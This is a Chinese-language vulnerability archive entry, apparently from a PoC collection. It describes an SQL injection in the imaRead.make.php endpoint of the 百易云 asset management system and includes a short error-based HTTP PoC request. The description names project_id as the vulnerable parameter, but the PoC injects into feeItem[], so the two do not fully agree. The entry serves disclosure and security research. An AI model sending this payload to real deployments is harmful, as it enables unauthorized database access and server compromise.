---
title: 百易云资产管理运营系统 /adminx/imaRead.make.php SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,HW-2025
vendor: 百易
product: 百易云资产管理运营系统
published: '2025-07-08'
poc: Public
language: http
source: https://gobysec.net/updates#Baiyi
biupoc_url: https://poc.biu.life/ti/PbQHRto7BsguELoLRZPAR8EqFxuTbn5anEcEz0dxHOM4qFzbp39gBcIqTEo39KB54VCWjGQqFX0pV8eZ-qk5b3DCUqO8Y4vGXY4tDaMkDC6RKA8JT-Lr5UAxBRaQXY9MfMGZfLuA
references:
- https://cn-sec.com/archives/4227144.html
- https://www.wlaqsys.com/archives/12341
- https://www.wlaqsys.com/archives/12328
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/33
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_623.html
- https://www.wlaqsys.com/page/3
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 百易云资产管理运营系统 /adminx/imaRead.make.php SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PbQHRto7BsguELoLRZPAR8EqFxuTbn5anEcEz0dxHOM4qFzbp39gBcIqTEo39KB54VCWjGQqFX0pV8eZ-qk5b3DCUqO8Y4vGXY4tDaMkDC6RKA8JT-Lr5UAxBRaQXY9MfMGZfLuA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：百易云资产管理运营系统
- **收录日期**：2025-07-08
- **PoC 状态**：Public

## 描述

百易云资产管理运营系统是一款专为资产管理和运营设计的软件，提供高效的资产管理解决方案。系统在接口imaRead.make.php和leaseImaRead.make.php中，未对用户输入的project_id参数进行过滤，导致SQL注入漏洞。攻击者可以利用此漏洞获取数据库中的敏感信息（如管理员密码、用户数据），甚至通过高权限写入木马，进一步控制服务器。

## PoC

```http
POST /adminx/imaRead.make.php?act=remake HTTP/1.1
feeItem[]=1+AND+updatexml(1,concat(0x7e,md5(12345678)),1)
```

独立文件：[`pocs/2025/2025_百易云资产管理运营系统-adminx-imaread-make-php-sql-注入漏洞.http`](../../pocs/2025/2025_百易云资产管理运营系统-adminx-imaread-make-php-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Baiyi
- https://cn-sec.com/archives/4227144.html
- https://www.wlaqsys.com/archives/12341
- https://www.wlaqsys.com/archives/12328
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/33
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_623.html
- https://www.wlaqsys.com/page/3
- https://zhuanlan.zhihu.com/p/1932214870562047555
